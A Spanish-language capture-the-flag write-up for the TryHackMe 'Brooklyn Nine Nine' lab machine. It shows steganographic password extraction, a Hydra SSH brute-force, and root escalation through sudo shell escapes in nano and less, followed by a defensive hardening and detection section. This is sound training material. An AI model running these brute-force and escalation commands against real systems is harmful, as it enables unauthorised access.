# Brooklyn Nine Nine

**Conceptos clave:** Anonymous FTP, Steganography (Steghide), SSH Brute-Force (Hydra), Source Code OSINT, Sudo Misconfiguration (GTFOBins: nano / less), Privilege Escalation.
**Dificultad:** 🟢 Fácil
**Plataforma:** TryHackMe (room: Brooklyn Nine Nine, by Fsociety2006)
**Fecha:** 28 de noviembre de 2026

## Resumen
Compromiso de la máquina **Brooklyn Nine Nine** (Linux/Ubuntu), una máquina introductoria con **dos vías de intrusión** independientes que convergen en una escalada de privilegios por configuración insegura de `sudo`. La primera ruta aprovecha **esteganografía** en una imagen servida por el servidor web para recuperar la contraseña SSH del usuario `holt`. La segunda ruta parte de un **FTP anónimo** que expone una nota indicando que el usuario `jake` tiene una contraseña débil, lo que habilita un **ataque de fuerza bruta** por SSH. En ambos casos la escalada a `root` se consigue abusando de binarios permitidos vía `sudo` sin contraseña (`nano` o `less`) documentados en **GTFOBins**.

---

## 1. Reconocimiento (Recon)

### 1.1 Escaneo de puertos
```bash
nmap -p- --open -T4 -n -sS -v <IP>
nmap -p 21,22,80 -sC -sV -oN targeted <IP>
```

**Servicios descubiertos:**
* `21/tcp`: FTP (**vsftpd 3.0.3**) — el script `ftp-anon` de Nmap indica que el **login anónimo está permitido**.
* `22/tcp`: SSH (OpenSSH 7.6p1 — Ubuntu Bionic).
* `80/tcp`: HTTP (Apache httpd 2.4.29).

---

## 2. Acceso Inicial — Ruta A (Esteganografía → holt)

### 2.1 Enumeración web y pista en el código fuente
Al visitar `http://<IP>/` solo aparece una imagen de la serie. Inspeccionando el **código fuente** (`Ctrl+U`) se descubre un comentario HTML dejado por el autor que sugiere revisar la imagen en busca de datos ocultos y menciona a un usuario.

### 2.2 Extracción esteganográfica con Steghide
Descargamos la imagen y comprobamos si contiene datos incrustados:
```bash
wget http://<IP>/brooklyn99.jpg
steghide info brooklyn99.jpg
steghide extract -sf brooklyn99.jpg        # passphrase vacía (Enter)
```
La extracción revela un archivo de texto (`message.txt`) con la **contraseña del usuario `holt`**.

### 2.3 Acceso por SSH
```bash
ssh holt@<IP>
cat /home/holt/user.txt
```

---

## 2'. Acceso Inicial — Ruta B (FTP anónimo → jake)

### 2'.1 FTP anónimo
```bash
ftp <IP>
# user: anonymous   pass: (vacío)
ftp> ls
ftp> get note_to_jake.txt
```
La nota indica que **jake usa una contraseña débil** y que debería cambiarla.

### 2'.2 Fuerza bruta SSH (Hydra)
```bash
hydra -l jake -P /usr/share/wordlists/rockyou.txt ssh://<IP>
```
Obtenida la credencial de `jake`, accedemos por SSH:
```bash
ssh jake@<IP>
```

---

## 3. Escalada de Privilegios

### 3.1 Enumeración de sudo
```bash
sudo -l
```
Según el usuario comprometido, el sistema permite ejecutar un binario como `root` **sin contraseña**:
* `holt` → `/bin/nano`
* `jake` → `/usr/bin/less`

### 3.2 Explotación vía GTFOBins
**Con `less` (usuario jake):**
```bash
sudo less /etc/profile
# dentro de less:
!/bin/sh
```
O leer directamente la flag: `sudo less /root/root.txt`.

**Con `nano` (usuario holt):**
```bash
sudo nano
# dentro de nano (GTFOBins):
^R^X
reset; sh 1>&0 2>&0
```
O leer directamente la flag: `sudo nano /root/root.txt`.

**Resultado:** shell interactiva como `root` y lectura de `/root/root.txt`.

## 4. Flags
| Flag | Ruta |
|------|------|
| `user.txt` | `/home/holt/user.txt` (o `/home/jake/user.txt` según la ruta) |
| `root.txt` | `/root/root.txt` |

---

## 5. Blue Team — Defensa y Hardening
Perspectiva defensiva: cómo se habría detectado y evitado cada paso de este ataque.

### 5.1 FTP anónimo e información sensible expuesta
* **Remediación:** deshabilitar el login anónimo en vsftpd (`anonymous_enable=NO`). Nunca almacenar notas, credenciales ni pistas en recursos accesibles sin autenticación. Si el FTP anónimo es imprescindible, limitarlo a un directorio *chroot* vacío y de solo lectura.
* **Detección:** monitorizar `vsftpd.log` en busca de sesiones `USER anonymous` y descargas (`RETR`). Una regla SIEM que alerte sobre logins anónimos seguidos de transferencias es de bajo ruido y alto valor.

### 5.2 Esteganografía y fuga de credenciales vía web
* **Remediación:** revisar los archivos (imágenes incluidas) antes de publicarlos; la esteganografía con contraseña vacía es trivial de revertir. Eliminar comentarios HTML con pistas o rutas internas antes de desplegar a producción. Rotar de inmediato cualquier credencial que haya podido quedar incrustada.
* **Detección:** integrar un escaneo de secretos (p. ej. *gitleaks*/*trufflehog*) en el pipeline CI/CD y auditorías DAST que revisen el código fuente servido en busca de comentarios con información sensible.

### 5.3 Contraseñas débiles y fuerza bruta SSH
* **Remediación:** aplicar una política de contraseñas robusta y, preferiblemente, **autenticación por clave pública** deshabilitando el login por contraseña (`PasswordAuthentication no`). Restringir el acceso SSH por red (VPN / allowlist de IPs).
* **Detección y contención:** desplegar **fail2ban** o un *rate-limiting* equivalente para bloquear IPs tras varios intentos fallidos. Alertar en el SIEM sobre ráfagas de `Failed password` en `/var/log/auth.log` desde una misma IP (firma típica de Hydra). Considerar MFA en SSH (p. ej. `pam_google_authenticator`).

### 5.4 Escalada por sudo (nano / less como root)
* **Remediación — principio de mínimo privilegio:** nunca conceder vía `sudo` binarios que permitan *shell escape* (`nano`, `less`, `vim`, `more`, `man`, etc.). Si un usuario necesita editar/leer un archivo concreto, usar herramientas sin escape o un wrapper restringido; evitar comodines y `NOPASSWD` genéricos. Revisar `/etc/sudoers` contra la base de datos de **GTFOBins**.
* **Detección:** auditar con **auditd** la ejecución de binarios SUID y de comandos `sudo` (`type=USER_CMD`). Alertar cuando `less`/`nano` se invoquen bajo sudo o generen un proceso hijo `/bin/sh`, un patrón anómalo e indicativo de abuso.

### 5.5 Hardening general
* Mantener actualizados el sistema y los servicios (vsftpd, OpenSSH, Apache).
* Minimizar la superficie de ataque: cerrar FTP si no es necesario y servir solo los puertos imprescindibles.
* Centralizar logs (FTP, SSH, sudo, auditd) en un SIEM y establecer alertas sobre la cadena completa observada aquí: acceso anónimo → descarga → login SSH → `sudo` con escape de shell.

*Escrito por Juan Merino Garrido – Estudiante de Ingeniería Informática*
